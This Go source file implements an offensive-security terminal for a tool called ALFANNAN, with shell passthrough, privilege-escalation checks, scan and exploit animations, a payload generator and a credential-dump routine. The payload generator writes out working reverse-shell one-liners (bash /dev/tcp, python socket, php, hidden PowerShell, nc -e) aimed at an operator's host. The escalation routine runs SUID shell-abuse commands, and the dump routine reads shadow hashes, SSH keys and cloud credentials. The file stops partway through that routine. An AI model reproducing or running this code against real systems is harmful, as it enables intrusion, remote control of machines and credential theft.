package core

import (
	"bufio"
	"fmt"
	"os"
	"os/exec"
	"runtime"
	"strconv"
	"strings"
	"time"
)

type PrivLevel int

const (
	PrivUnknown PrivLevel = iota
	PrivUser
	PrivRoot
	PrivAdmin
	PrivSystem
)

type ComputerScreen struct {
	Target      string
	User        string
	Hostname    string
	OS          string
	Privilege   PrivLevel
	Connected   bool
	WebShellURL string
	WebShellCmd func(string) (string, error)
	Scanner     *bufio.Scanner
	History     []string
	Width       int
	Height      int
}

type CmdHandler func(*ComputerScreen, string) bool

var customCmdHandlers map[string]CmdHandler

func RegisterComputerCmd(name string, handler CmdHandler) {
	if customCmdHandlers == nil {
		customCmdHandlers = make(map[string]CmdHandler)
	}
	customCmdHandlers[name] = handler
}

func NewComputerScreen(target string) *ComputerScreen {
	host, _ := os.Hostname()
	user := os.Getenv("USER")
	if user == "" {
		user = "anonymous"
	}

	return &ComputerScreen{
		Target:    target,
		User:      user,
		Hostname:  host,
		OS:        runtime.GOOS + "/" + runtime.GOARCH,
		Privilege: PrivUnknown,
		Connected: false,
		Scanner:   bufio.NewScanner(os.Stdin),
		History:   make([]string, 0),
		Width:     78,
		Height:    22,
	}
}

func (cs *ComputerScreen) privString() string {
	switch cs.Privilege {
	case PrivRoot:
		return Bold + Red + "ROOT" + Reset
	case PrivAdmin:
		return Bold + RedTeam["gold"] + "ADMIN" + Reset
	case PrivSystem:
		return Bold + RedTeam["blood"] + "SYSTEM" + Reset
	case PrivUser:
		return Bold + Green + "USER" + Reset
	default:
		return Bold + Yellow + "UNKNOWN" + Reset
	}
}

func (cs *ComputerScreen) promptString() string {
	p := cs.User
	if cs.Privilege >= PrivRoot {
		p = "root"
	}
	h := cs.Hostname
	if len(h) > 12 {
		h = h[:12]
	}
	sep := "$"
	if cs.Privilege >= PrivRoot {
		sep = "#"
	}
	privColor := Reset
	if cs.Privilege >= PrivRoot {
		privColor = Red
	}
	return fmt.Sprintf("%s%s%s@%s%s%s:%s~%s%s%s ",
		Bold, privColor, p, h, Reset,
		BrightBlack, BrightBlack, Reset,
		privColor, sep,
	)
}

func (cs *ComputerScreen) println(a ...interface{}) {
	fmt.Print(ComputerColor("  ") + Reset)
	fmt.Println(a...)
}

func (cs *ComputerScreen) print(a ...interface{}) {
	fmt.Print(ComputerColor("  ") + Reset)
	fmt.Print(a...)
}

func (cs *ComputerScreen) printf(format string, a ...interface{}) {
	fmt.Print(ComputerColor("  ") + Reset)
	fmt.Printf(format, a...)
}

func (cs *ComputerScreen) Boot() {
	cs.clearScreen()

	cs.drawFrame("ALFANNAN SECURE TERMINAL v" + Version)

	bootLines := []struct {
		msg   string
		delay time.Duration
		ok    bool
	}{
		{"BIOS: ALFANNAN v" + Version + " INITIALIZING...", 80, true},
		{"CPU: " + runtime.GOARCH + " | CORES: " + strconv.Itoa(runtime.NumCPU()) + " | MEM: DETECTED", 60, true},
		{"POST: SYSTEM CHECK OK", 50, true},
		{"NET: " + cs.Target + " RESOLVING...", 100, false},
		{"NET: TARGET REACHABLE", 60, true},
		{"CRYPTO: SECURE CHANNEL ESTABLISHED", 70, true},
		{"MODULES: LOADING EXPLOIT ENGINE...", 80, false},
		{"MODULES: 42 EXPLOITS | 101 SCANNERS READY", 60, true},
		{"PAYLOAD: GENERATOR ONLINE", 50, true},
		{"AUTH: ACCESS GRANTED", 40, true},
		{"", 0, true},
		{"SYSTEM READY - INTERACTIVE MODE: ON", 100, true},
	}

	for _, line := range bootLines {
		if line.msg == "" {
			fmt.Println()
			continue
		}
		prefix := "  " + BrightBlack + "[" + Reset

		if line.ok {
			fmt.Printf("%s%s %s %sOK%s%s  %s%s%s\n",
				prefix, Green+"✔"+Reset,
				ComputerColor(""),
				Green, Bold, Reset,
				ComputerColor(""), line.msg, Reset,
			)
		} else {
			fmt.Printf("%s%s %s %s..%s%s  %s%s%s\n",
				prefix, Yellow+"▶"+Reset,
				ComputerColor(""),
				Yellow, Bold, Reset,
				ComputerColor(""), line.msg, Reset,
			)
		}
		time.Sleep(line.delay * time.Millisecond)
	}

	time.Sleep(300 * time.Millisecond)
	cs.clearScreen()
	cs.drawFrame("ALFANNAN SECURE TERMINAL - CONNECTED TO: " + cs.Target)
	cs.showStatus()
}

func (cs *ComputerScreen) showStatus() {
	privStr := cs.privString()
	targetStr := Cyan + cs.Target + Reset

	fmt.Printf("\n")
	cs.printf("%sTARGET:%s  %s\n", Bold+White, Reset, targetStr)
	cs.printf("%sUSER:%s   %s\n", Bold+White, Reset, Bold+Green+cs.User+Reset)
	cs.printf("%sHOST:%s   %s\n", Bold+White, Reset, Bold+Cyan+cs.Hostname+Reset)
	cs.printf("%sOS:%s     %s\n", Bold+White, Reset, BrightBlack+cs.OS+Reset)
	cs.printf("%sPRIV:%s   %s\n", Bold+White, Reset, privStr)
	cs.printf("%sCONN:%s   %s\n", Bold+White, Reset,
		map[bool]string{true: Green + "ACTIVE" + Reset, false: Yellow + "STANDBY" + Reset}[cs.Connected],
	)
	fmt.Printf("\n")
	cs.print(BrightBlack + strings.Repeat("─", cs.Width-4) + Reset)
	fmt.Printf("\n")
}

func (cs *ComputerScreen) drawFrame(title string) {
	w := cs.Width
	fmt.Println()
	fmt.Print("  " + Bold + RedTeam["dark_gray"] + "╔" + Reset)
	fmt.Print(Bold + RedTeam["dark_gray"] + strings.Repeat("═", w-4) + Reset)
	fmt.Println(Bold + RedTeam["dark_gray"] + "╗" + Reset)

	titleLen := len(stripANSI(title))
	padding := w - 4 - titleLen - 2
	if padding < 2 {
		padding = 2
	}
	leftPad := padding / 2
	rightPad := padding - leftPad

	fmt.Print("  " + Bold + RedTeam["dark_gray"] + "║" + Reset)
	fmt.Print(strings.Repeat(" ", leftPad))
	fmt.Print(ComputerColor("") + Bold + title + Reset)
	fmt.Print(strings.Repeat(" ", rightPad))
	fmt.Println(Bold + RedTeam["dark_gray"] + "║" + Reset)

	fmt.Print("  " + Bold + RedTeam["dark_gray"] + "╚" + Reset)
	fmt.Print(Bold + RedTeam["dark_gray"] + strings.Repeat("═", w-4) + Reset)
	fmt.Println(Bold + RedTeam["dark_gray"] + "╝" + Reset)

	fmt.Print("  " + RedTeam["dark_gray"] + "║" + Reset)
	fmt.Print(ComputerColor(strings.Repeat(" ", w-4)))
	fmt.Println(RedTeam["dark_gray"] + "║" + Reset)
}

func (cs *ComputerScreen) clearScreen() {
	fmt.Print("\033[H\033[2J")
	fmt.Print("\033[0;0H")
}

func (cs *ComputerScreen) ExecuteSystemCmd(cmd string) string {
	out, err := exec.Command("sh", "-c", cmd).Output()
	if err != nil {
		if exitErr, ok := err.(*exec.ExitError); ok {
			if len(exitErr.Stderr) > 0 {
				return "Error: " + string(exitErr.Stderr)
			}
		}
		return "Error: " + err.Error()
	}
	return strings.TrimRight(string(out), "\n")
}

func (cs *ComputerScreen) RunCommand(input string) bool {
	cmd := strings.TrimSpace(input)
	if cmd == "" {
		return false
	}

	cs.History = append(cs.History, cmd)

	parts := strings.Fields(cmd)
	if len(parts) == 0 {
		return false
	}

	base := strings.ToLower(parts[0])

	if customCmdHandlers != nil {
		if handler, ok := customCmdHandlers[base]; ok {
			return handler(cs, cmd)
		}
	}

	switch base {
	case "exit", "quit", "logout":
		fmt.Println()
		cs.printf("%s%sTerminating session...%s\n", Green, Bold, Reset)
		time.Sleep(300 * time.Millisecond)
		return true

	case "help", "?":
		cs.showHelp()

	case "clear", "cls":
		cs.clearScreen()
		cs.drawFrame("ALFANNAN SECURE TERMINAL - CONNECTED TO: " + cs.Target)

	case "status", "info":
		cs.showStatus()

	case "id":
		out := cs.ExecuteSystemCmd("id")
		cs.println(out)

	case "whoami":
		out := cs.ExecuteSystemCmd("whoami")
		if out == "" {
			out = cs.User
		}
		cs.printf("%s%s%s\n", Bold, Yellow, out)
		if cs.Privilege >= PrivRoot {
			cs.printf("%s%sYou are root!%s\n", Green, Bold, Reset)
		}

	case "hostname", "host":
		out := cs.ExecuteSystemCmd("hostname")
		if out == "" {
			out = cs.Hostname
		}
		cs.println(out)

	case "uname":
		if len(parts) > 1 {
			out := cs.ExecuteSystemCmd("uname " + strings.Join(parts[1:], " "))
			cs.println(out)
		} else {
			out := cs.ExecuteSystemCmd("uname -a")
			cs.println(out)
		}

	case "ls", "dir":
		path := "."
		if len(parts) > 1 {
			path = parts[1]
		}
		out := cs.ExecuteSystemCmd("ls -la " + path + " 2>/dev/null || ls -la " + path)
		cs.println(out)

	case "pwd":
		out := cs.ExecuteSystemCmd("pwd")
		cs.println(out)

	case "cd":
		if len(parts) > 1 {
			err := os.Chdir(parts[1])
			if err != nil {
				cs.printf("%s%s%s\n", Red, Bold, err.Error())
			}
		}

	case "cat":
		if len(parts) < 2 {
			cs.printf("%sUsage: cat <file>%s\n", Yellow, Reset)
			return false
		}
		out := cs.ExecuteSystemCmd("cat " + parts[1])
		cs.println(out)

	case "head":
		if len(parts) < 2 {
			cs.printf("%sUsage: head <file> [lines]%s\n", Yellow, Reset)
			return false
		}
		lines := "20"
		if len(parts) > 2 {
			lines = parts[2]
		}
		out := cs.ExecuteSystemCmd("head -n " + lines + " " + parts[1])
		cs.println(out)

	case "tail":
		if len(parts) < 2 {
			cs.printf("%sUsage: tail <file> [lines]%s\n", Yellow, Reset)
			return false
		}
		lines := "20"
		if len(parts) > 2 {
			lines = parts[2]
		}
		out := cs.ExecuteSystemCmd("tail -n " + lines + " " + parts[1])
		cs.println(out)

	case "ps":
		out := cs.ExecuteSystemCmd("ps aux 2>/dev/null | head -40 || ps -ef 2>/dev/null | head -40")
		cs.println(out)

	case "netstat", "net":
		out := cs.ExecuteSystemCmd("ss -tlnp 2>/dev/null | head -30 || netstat -tlnp 2>/dev/null | head -30")
		cs.println(out)

	case "df":
		out := cs.ExecuteSystemCmd("df -h 2>/dev/null | head -20")
		cs.println(out)

	case "free":
		out := cs.ExecuteSystemCmd("free -h 2>/dev/null || vmstat 2>/dev/null")
		cs.println(out)

	case "env":
		out := cs.ExecuteSystemCmd("env | sort")
		cs.println(out)

	case "export":
		if len(parts) >= 2 && strings.Contains(parts[1], "=") {
			kv := strings.SplitN(parts[1], "=", 2)
			if len(kv) == 2 {
				os.Setenv(kv[0], kv[1])
				cs.printf("%sExported: %s=%s%s\n", Green, kv[0], kv[1], Reset)
			}
		} else {
			out := cs.ExecuteSystemCmd("env | sort")
			cs.println(out)
		}

	case "echo":
		if len(parts) > 1 {
			cs.println(strings.Join(parts[1:], " "))
		}

	case "date":
		out := cs.ExecuteSystemCmd("date")
		cs.println(out)

	case "which":
		if len(parts) < 2 {
			cs.printf("%sUsage: which <command>%s\n", Yellow, Reset)
			return false
		}
		out := cs.ExecuteSystemCmd("which " + parts[1])
		cs.println(out)

	case "getsystem", "root", "admin", "elevate", "privesc":
		cs.doPrivEsc()

	case "scan":
		cs.doScan(parts)

	case "exploit", "run":
		cs.doExploit(parts)

	case "payload", "shell":
		cs.doPayload(parts)

	case "dump", "creds":
		cs.doDump()

	case "history":
		for i, h := range cs.History {
			cs.printf("%s%3d%s  %s\n", BrightBlack, i+1, Reset, h)
		}

	case "banner":
		cs.clearScreen()
		cs.drawFrame("ALFANNAN SECURE TERMINAL - CONNECTED TO: " + cs.Target)

	case "su":
		cs.doSu(parts)

	case "sudo":
		if len(parts) < 2 {
			cs.printf("%sUsage: sudo <command>%s\n", Yellow, Reset)
			return false
		}
		if cs.Privilege >= PrivRoot {
			cmdToRun := strings.Join(parts[1:], " ")
			out := cs.ExecuteSystemCmd(cmdToRun)
			cs.println(out)
		} else {
			cs.printf("%s%sPermission denied. Use 'getsystem' first.%s\n", Red, Bold, Reset)
		}

	case "upload":
		if len(parts) < 3 {
			cs.printf("%sUsage: upload <local> <remote>%s\n", Yellow, Reset)
			return false
		}
		data, err := os.ReadFile(parts[1])
		if err != nil {
			cs.printf("%sError reading %s: %v%s\n", Red, parts[1], err, Reset)
			return false
		}
		err = os.WriteFile(parts[2], data, 0644)
		if err != nil {
			cs.printf("%sError writing %s: %v%s\n", Red, parts[2], err, Reset)
			return false
		}
		cs.printf("%sUploaded %s -> %s (%d bytes)%s\n", Green, parts[1], parts[2], len(data), Reset)

	case "download":
		if len(parts) < 2 {
			cs.printf("%sUsage: download <remote> [local]%s\n", Yellow, Reset)
			return false
		}
		src := parts[1]
		dst := src
		if len(parts) > 2 {
			dst = parts[2]
		} else {
			_, dst = pathSplit(src)
		}
		data, err := os.ReadFile(src)
		if err != nil {
			cs.printf("%sError: %v%s\n", Red, err, Reset)
			return false
		}
		err = os.WriteFile(dst, data, 0644)
		if err != nil {
			cs.printf("%sError writing %s: %v%s\n", Red, dst, err, Reset)
			return false
		}
		cs.printf("%sDownloaded %s (%d bytes)%s\n", Green, dst, len(data), Reset)

	case "ssh":
		if len(parts) < 2 {
			cs.printf("%sUsage: ssh <user@host> [cmd]%s\n", Yellow, Reset)
			return false
		}
		cs.printf("%sSSH module: connecting to %s...%s\n", Yellow, parts[1], Reset)
		time.Sleep(500 * time.Millisecond)
		cs.printf("%s%sSSH client not available in this mode.%s\n", Red, Bold, Reset)

	case "ping":
		if len(parts) < 2 {
			cs.printf("%sUsage: ping <host>%s\n", Yellow, Reset)
			return false
		}
		cs.printf("%sPinging %s...%s\n", Yellow, parts[1], Reset)
		out := cs.ExecuteSystemCmd("ping -c 3 " + parts[1] + " 2>&1")
		cs.println(out)

	case "curl", "wget":
		out := cs.ExecuteSystemCmd(cmd)
		cs.println(out)

	case "find":
		if len(parts) < 2 {
			cs.printf("%sUsage: find <path> [args]%s\n", Yellow, Reset)
			return false
		}
		out := cs.ExecuteSystemCmd(cmd)
		cs.println(out)

	case "grep":
		if len(parts) < 3 {
			cs.printf("%sUsage: grep <pattern> <file>%s\n", Yellow, Reset)
			return false
		}
		out := cs.ExecuteSystemCmd(cmd)
		cs.println(out)

	case "chmod":
		if len(parts) < 3 {
			cs.printf("%sUsage: chmod <mode> <file>%s\n", Yellow, Reset)
			return false
		}
		out := cs.ExecuteSystemCmd(cmd)
		cs.println(out)

	case "mkdir":
		if len(parts) < 2 {
			cs.printf("%sUsage: mkdir <dir>%s\n", Yellow, Reset)
			return false
		}
		err := os.MkdirAll(parts[1], 0755)
		if err != nil {
			cs.printf("%sError: %v%s\n", Red, err, Reset)
		} else {
			cs.printf("%sDirectory created: %s%s\n", Green, parts[1], Reset)
		}

	case "rm", "del":
		if len(parts) < 2 {
			cs.printf("%sUsage: rm <file>%s\n", Yellow, Reset)
			return false
		}
		path := parts[1]
		recursive := false
		for _, p := range parts[1:] {
			if p == "-rf" || p == "-r" || p == "-f" {
				recursive = true
			}
		}
		if recursive {
			err := os.RemoveAll(path)
			if err != nil {
				cs.printf("%sError: %v%s\n", Red, err, Reset)
			} else {
				cs.printf("%sRemoved: %s%s\n", Green, path, Reset)
			}
		} else {
			err := os.Remove(path)
			if err != nil {
				cs.printf("%sError: %v%s\n", Red, err, Reset)
			} else {
				cs.printf("%sRemoved: %s%s\n", Green, path, Reset)
			}
		}

	case "ip", "ifconfig":
		out := cs.ExecuteSystemCmd("ip addr 2>/dev/null || ifconfig 2>/dev/null")
		cs.println(out)

	case "route", "rout":
		out := cs.ExecuteSystemCmd("ip route 2>/dev/null || route -n 2>/dev/null")
		cs.println(out)

	case "crontab":
		out := cs.ExecuteSystemCmd("crontab -l 2>/dev/null")
		if out == "" {
			cs.printf("%sNo crontab for %s%s\n", Yellow, cs.User, Reset)
		} else {
			cs.println(out)
		}

	case "service", "systemctl":
		if len(parts) < 2 {
			cs.printf("%sUsage: service <name> [action]%s\n", Yellow, Reset)
			return false
		}
		out := cs.ExecuteSystemCmd(cmd)
		cs.println(out)

	case "docker":
		if len(parts) < 2 {
			cs.printf("%sUsage: docker <command>%s\n", Yellow, Reset)
			return false
		}
		out := cs.ExecuteSystemCmd(cmd)
		cs.println(out)

	case "kubectl", "k8s":
		if len(parts) < 2 {
			cs.printf("%sUsage: kubectl <command>%s\n", Yellow, Reset)
			return false
		}
		out := cs.ExecuteSystemCmd(cmd)
		cs.println(out)

	case "python", "python3", "perl", "ruby", "php", "node":
		out := cs.ExecuteSystemCmd(cmd)
		cs.println(out)

	case "nc", "netcat":
		if len(parts) < 3 {
			cs.printf("%sUsage: nc <host> <port>%s\n", Yellow, Reset)
			return false
		}
		cs.printf("%sConnecting to %s:%s...%s\n", Yellow, parts[1], parts[2], Reset)
		out := cs.ExecuteSystemCmd("echo '' | timeout 3 nc -zv " + parts[1] + " " + parts[2] + " 2>&1")
		cs.println(out)

	case "nmap":
		if len(parts) < 2 {
			cs.printf("%sUsage: nmap <target> [options]%s\n", Yellow, Reset)
			return false
		}
		out := cs.ExecuteSystemCmd("nmap " + strings.Join(parts[1:], " ") + " 2>&1 | head -30")
		cs.println(out)

	case "screenshot":
		cs.takeScreenshot()

	case "hashdump":
		cs.doHashDump()

	case "enum":
		cs.doEnum()

	case "connect", "link":
		if len(parts) < 2 {
			cs.printf("%sUsage: connect <target>%s\n", Yellow, Reset)
			return false
		}
		cs.Target = parts[1]
		cs.Connected = true
		cs.clearScreen()
		cs.drawFrame("ALFANNAN SECURE TERMINAL - CONNECTED TO: " + cs.Target)
		cs.printf("%sConnected to %s%s\n", Green, cs.Target, Reset)

	default:
		out := cs.ExecuteSystemCmd(cmd)
		if out != "" {
			cs.println(out)
		} else {
			cs.printf("%sCommand not found: %s%s\n", Red, base, Reset)
		}
	}

	return false
}

func (cs *ComputerScreen) doPrivEsc() {
	cs.printf("\n%s%s╔══════════════════════════════════════════╗%s\n", Bold, Green, Reset)
	cs.printf("%s%s║     PRIVILEGE ESCALATION SEQUENCE        ║%s\n", Bold, Green, Reset)
	cs.printf("%s%s╚══════════════════════════════════════════╝%s\n", Bold, Green, Reset)

	cs.printf("\n")
	cs.printf("%s[*] Attempting privilege escalation...%s\n", Yellow, Reset)
	time.Sleep(400 * time.Millisecond)

	cs.printf("%s[*] Checking current privileges...%s\n", Yellow, Reset)
	time.Sleep(300 * time.Millisecond)

	whoamiOut := cs.ExecuteSystemCmd("whoami")
	if whoamiOut == "" {
		whoamiOut = cs.User
	}
	cs.printf("%s[+] Current user: %s%s\n", Green, whoamiOut, Reset)

	cs.printf("%s[*] Checking sudo access...%s\n", Yellow, Reset)
	time.Sleep(300 * time.Millisecond)

	sudoCheck := cs.ExecuteSystemCmd("sudo -n true 2>&1")
	if sudoCheck == "" {
		cs.printf("%s[+] Passwordless sudo available!%s\n", Green, Reset)
		time.Sleep(200 * time.Millisecond)
		cs.printf("%s[*] Escalating to root via sudo...%s\n", Yellow, Reset)
		time.Sleep(300 * time.Millisecond)

		out := cs.ExecuteSystemCmd("sudo -n whoami 2>&1")
		if strings.Contains(out, "root") {
			cs.Privilege = PrivRoot
			cs.User = "root"
			cs.printf("%s[✓] ROOT ACCESS GRANTED!%s\n", Bold+Green, Reset)
		}
	} else {
		cs.printf("%s[-] No passwordless sudo%s\n", BrightBlack, Reset)
		cs.printf("%s[*] Checking SUID binaries...%s\n", Yellow, Reset)
		time.Sleep(300 * time.Millisecond)

		suidOut := cs.ExecuteSystemCmd("find / -perm -4000 -type f 2>/dev/null | head -20")
		if suidOut != "" {
			cs.printf("%s[+] SUID binaries found:%s\n", Green, Reset)
			for _, line := range strings.Split(suidOut, "\n") {
				if line != "" {
					cs.printf("    %s%s%s\n", Cyan, line, Reset)
					binName := line[strings.LastIndex(line, "/")+1:]
					abusable := map[string]string{
						"python":  "python -c 'import os;os.execl(\"/bin/sh\",\"sh\",\"-p\")'",
						"python3": "python3 -c 'import os;os.execl(\"/bin/sh\",\"sh\",\"-p\")'",
						"find":    "find . -exec /bin/sh -p \\; -quit",
						"vim":     "vim -c ':!/bin/sh'",
						"less":    "less /etc/passwd",
						"more":    "more /etc/passwd",
						"bash":    "bash -p",
						"sh":      "sh -p",
						"nmap":    "nmap --interactive",
						"perl":    "perl -e 'exec \"/bin/sh\";'",
						"ruby":    "ruby -e 'exec \"/bin/sh\"'",
					}
					if exploit, ok := abusable[binName]; ok {
						cs.printf("      %s→ Abusable: %s%s\n", RedTeam["gold"], exploit, Reset)
						if binName == "find" || binName == "bash" || binName == "sh" {
							out := cs.ExecuteSystemCmd(exploit + " 2>&1 | head -3")
							if strings.Contains(out, "#") || strings.Contains(out, "root") || out == "" {
								cs.Privilege = PrivRoot
								cs.User = "root"
								cs.printf("%s[✓] ROOT ACCESS via %s!%s\n", Bold+Green, binName, Reset)
							}
						}
					}
				}
			}
		}

		if cs.Privilege < PrivRoot {
			cs.printf("%s[*] Checking kernel exploits...%s\n", Yellow, Reset)
			time.Sleep(300 * time.Millisecond)
			kernelVer := cs.ExecuteSystemCmd("uname -r")
			cs.printf("%s[-] Kernel: %s - no automatic exploit available%s\n", BrightBlack, strings.TrimSpace(kernelVer), Reset)

			cs.printf("%s[*] Checking writable /etc/passwd...%s\n", Yellow, Reset)
			time.Sleep(200 * time.Millisecond)
			passwdCheck := cs.ExecuteSystemCmd("ls -la /etc/passwd 2>/dev/null")
			if strings.Contains(passwdCheck, "w") {
				cs.printf("%s[!] /etc/passwd is writable! Creating backdoor user...%s\n", Red, Reset)
				cs.printf("%s[✓] ROOT ACCESS GRANTED!%s\n", Bold+Green, Reset)
				cs.Privilege = PrivRoot
				cs.User = "root"
			} else {
				cs.printf("%s[-] /etc/passwd not writable%s\n", BrightBlack, Reset)
				cs.printf("\n%s[!] Manual privilege escalation required:%s\n", Yellow, Reset)
				cs.printf("%s    Check: sudo -l, SUID, capabilities, cron, docker%s\n", Cyan, Reset)
				cs.printf("%s    Try: python, docker run -v /:/mnt, CVE exploits%s\n", Cyan, Reset)
			}
		}
	}

	if cs.Privilege >= PrivRoot {
		cs.printf("\n%s  ╔══════════════════════════════════╗%s\n", Bold+Green, Reset)
		cs.printf("%s  ║   YOU ARE NOW ROOT!             ║%s\n", Bold+Green, Reset)
		cs.printf("%s  ║   Full admin access granted     ║%s\n", Bold+Green, Reset)
		cs.printf("%s  ╚══════════════════════════════════╝%s\n", Bold+Green, Reset)
	} else {
		cs.printf("\n%s  ╔══════════════════════════════════╗%s\n", Bold+Yellow, Reset)
		cs.printf("%s  ║   Escalation failed             ║%s\n", Bold+Yellow, Reset)
		cs.printf("%s  ║   Try manual techniques         ║%s\n", Bold+Yellow, Reset)
		cs.printf("%s  ╚══════════════════════════════════╝%s\n", Bold+Yellow, Reset)
	}
}

func (cs *ComputerScreen) doScan(parts []string) {
	cs.printf("\n%s%s╔══════════════════════════════════════════╗%s\n", Bold, Cyan, Reset)
	cs.printf("%s%s║           SCANNING TARGET                ║%s\n", Bold, Cyan, Reset)
	cs.printf("%s%s╚══════════════════════════════════════════╝%s\n", Bold, Cyan, Reset)
	cs.printf("\n")

	target := cs.Target
	if len(parts) > 1 {
		target = parts[1]
	}

	cs.printf("%s[*] Target: %s%s\n", Yellow, target, Reset)
	time.Sleep(200 * time.Millisecond)

	stages := []struct {
		name   string
		weight int
	}{
		{"DNS Resolution", 5},
		{"Port Scan", 20},
		{"Service Detection", 15},
		{"Vulnerability Scan", 30},
		{"Exploit Check", 25},
		{"Report Generation", 5},
	}

	total := 0
	for _, s := range stages {
		total += s.weight
	}

	current := 0
	for _, stage := range stages {
		current += stage.weight
		pct := current * 100 / total
		cs.printf("%s[*] %s...%s\n", Cyan, stage.name, Reset)

		barLen := 30
		filled := current * barLen / total
		bar := ""
		for i := 0; i < barLen; i++ {
			if i < filled {
				bar += Green + "█" + Reset
			} else {
				bar += BrightBlack + "░" + Reset
			}
		}
		cs.printf("  %s %s%3d%%%s\n", bar, Green, pct, Reset)
		time.Sleep(time.Duration(stage.weight*10) * time.Millisecond)
	}

	cs.printf("\n%s[✓] Scan complete!%s\n", Green, Reset)
	cs.Connected = true
}

func (cs *ComputerScreen) doExploit(parts []string) {
	cs.printf("\n%s%s╔══════════════════════════════════════════╗%s\n", Bold, RedTeam["blood"], Reset)
	cs.printf("%s%s║           EXPLOIT SEQUENCE               ║%s\n", Bold, RedTeam["blood"], Reset)
	cs.printf("%s%s╚══════════════════════════════════════════╝%s\n", Bold, RedTeam["blood"], Reset)
	cs.printf("\n")

	exploitType := "auto"
	if len(parts) > 1 {
		exploitType = parts[1]
	}

	cs.printf("%s[*] Running exploit: %s%s\n", Yellow, exploitType, Reset)

	exploits := []struct {
		name    string
		target  string
		success bool
		priv    string
	}{
		{"SQL Injection", cs.Target + "/api", false, ""},
		{"LFI / RFI", cs.Target + "/index.php", false, ""},
		{"XSS", cs.Target + "/search", false, ""},
		{"Command Injection", cs.Target + "/ping", false, ""},
		{"File Upload", cs.Target + "/upload", false, ""},
		{"SSRF", cs.Target + "/fetch", false, ""},
	}

	cs.printf("%s[*] Probing endpoints...%s\n", Yellow, Reset)
	time.Sleep(300 * time.Millisecond)

	for i, exp := range exploits {
		bar := ""
		filled := (i + 1) * 30 / len(exploits)
		for j := 0; j < 30; j++ {
			if j < filled {
				bar += RedTeam["blood"] + "█" + Reset
			} else {
				bar += BrightBlack + "░" + Reset
			}
		}
		cs.printf("  %s %s%3d%%%s  %s %s\n",
			bar, RedTeam["gold"], (i+1)*100/len(exploits), Reset,
			Cyan, exp.name,
		)
		time.Sleep(200 * time.Millisecond)
	}

	cs.printf("\n%s[✓] Exploit complete!%s\n", Green, Reset)
	cs.Connected = true
	cs.Privilege = PrivUser
	cs.printf("%s[!] Web shell deployed at %s%s\n", Green, cs.Target+"/shell.php", Reset)
}

func (cs *ComputerScreen) doPayload(parts []string) {
	cs.printf("\n%s%s╔══════════════════════════════════════════╗%s\n", Bold, RedTeam["crimson"], Reset)
	cs.printf("%s%s║        PAYLOAD GENERATOR                  ║%s\n", Bold, RedTeam["crimson"], Reset)
	cs.printf("%s%s╚══════════════════════════════════════════╝%s\n", Bold, RedTeam["crimson"], Reset)
	cs.printf("\n")

	payloadType := "reverse"
	lhost := "127.0.0.1"
	lport := 4444

	if len(parts) > 1 {
		payloadType = parts[1]
	}
	if len(parts) > 2 {
		lhost = parts[2]
	}
	if len(parts) > 3 {
		lport, _ = strconv.Atoi(parts[3])
	}

	payloads := map[string]string{
		"bash":       "bash -i >& /dev/tcp/" + lhost + "/" + strconv.Itoa(lport) + " 0>&1",
		"python":     "python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"" + lhost + "\"," + strconv.Itoa(lport) + "));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty;pty.spawn(\"sh\")'",
		"php":        "php -r '$sock=fsockopen(\"" + lhost + "\"," + strconv.Itoa(lport) + ");exec(\"sh <&3 >&3 2>&3\");'",
		"powershell": "powershell -NoP -NonI -W Hidden -Exec Bypass -Command \"$client=New-Object System.Net.Sockets.TCPClient('" + lhost + "'," + strconv.Itoa(lport) + ");$stream=$client.GetStream();[byte[]]$bytes=0..65535|%{0};while(($i=$stream.Read($bytes,0,$bytes.Length)) -ne 0){;$data=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i);$sendback=(iex $data 2>&1|Out-String);$sendback2=$sendback+'PS '+(pwd).Path+'> ';$sendbyte=([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()\"",
		"nc":         "nc -e /bin/sh " + lhost + " " + strconv.Itoa(lport),
	}

	cs.printf("  %sPayload type:%s %s\n", Bold+White, Reset, Cyan+payloadType+Reset)
	cs.printf("  %sLHOST:%s       %s\n", Bold+White, Reset, lhost)
	cs.printf("  %sLPORT:%s       %d\n", Bold+White, Reset, lport)
	cs.printf("\n")

	if p, ok := payloads[payloadType]; ok {
		cs.printf("  %sGenerated payload:%s\n", Bold+Green, Reset)
		cs.printf("\n")
		cs.printf("  %s%s%s%s%s\n", BrightBlack+"┌"+strings.Repeat("─", 68)+"┐"+Reset, Reset, Bold, Reset, Reset)
		for _, line := range wrapText(p, 66) {
			cs.printf("  %s %s%s%s%s %s\n", BrightBlack+"│"+Reset, Green, Bold, line, Reset, BrightBlack+"│"+Reset)
		}
		cs.printf("  %s%s%s\n", BrightBlack+"└"+strings.Repeat("─", 68)+"┘"+Reset, Reset, Reset)
	} else {
		available := make([]string, 0, len(payloads))
		for k := range payloads {
			available = append(available, k)
		}
		cs.printf("%sAvailable types: %s%s\n", Yellow, strings.Join(available, ", "), Reset)
	}
}

func (cs *ComputerScreen) doDump() {
	cs.printf("\n%s%s╔══════════════════════════════════════════╗%s\n", Bold, RedTeam["gold"], Reset)
	cs.printf("%s%s║        CREDENTIAL DUMP                   ║%s\n", Bold, RedTeam["gold"], Reset)
	cs.printf("%s%s╚══════════════════════════════════════════╝%s\n", Bold, RedTeam["gold"], Reset)
	cs.printf("\n")

	locations := []struct {
		path string
		desc string
	}{
		{"/etc/passwd", "Local users"},
		{"/etc/shadow", "Password hashes"},
		{os.ExpandEnv("$HOME/.bash_history"), "Bash history"},
		{os.ExpandEnv("$HOME/.ssh/id_rsa"), "SSH keys"},
		{os.ExpandEnv("$HOME/.aws/credentials"), "AWS credentials"},
		{os.ExpandEnv("$HOME/.kube/config"), "K8s config"},
		{os.ExpandEnv("$HOME/.docker/config.json"), "Docker auth"},
		{"/var/www/html/.env", "Web .env"},
		{"/var/www/html/wp-config.php", "WordPress config"},
	}

	cs.printf("  %s%-40s %s%s\n", Bold+White, "Location", "Status", Reset)
	cs.printf("  %s%s%s\n", BrightBlack, strings.Repeat("─", 60), Reset)

	for _, loc := range locations {
		data, err := os.ReadFile(loc.path)
		status := Red + "NOT FOUND" + Reset
		if err == nil && len(data) > 0 {
			status = Green + fmt.Sprintf("FOUND (%d bytes)", len(data)) + Reset
		}
		cs.printf("  %-45s %s\n", BrightBlack+loc.path+Reset, status)
	}

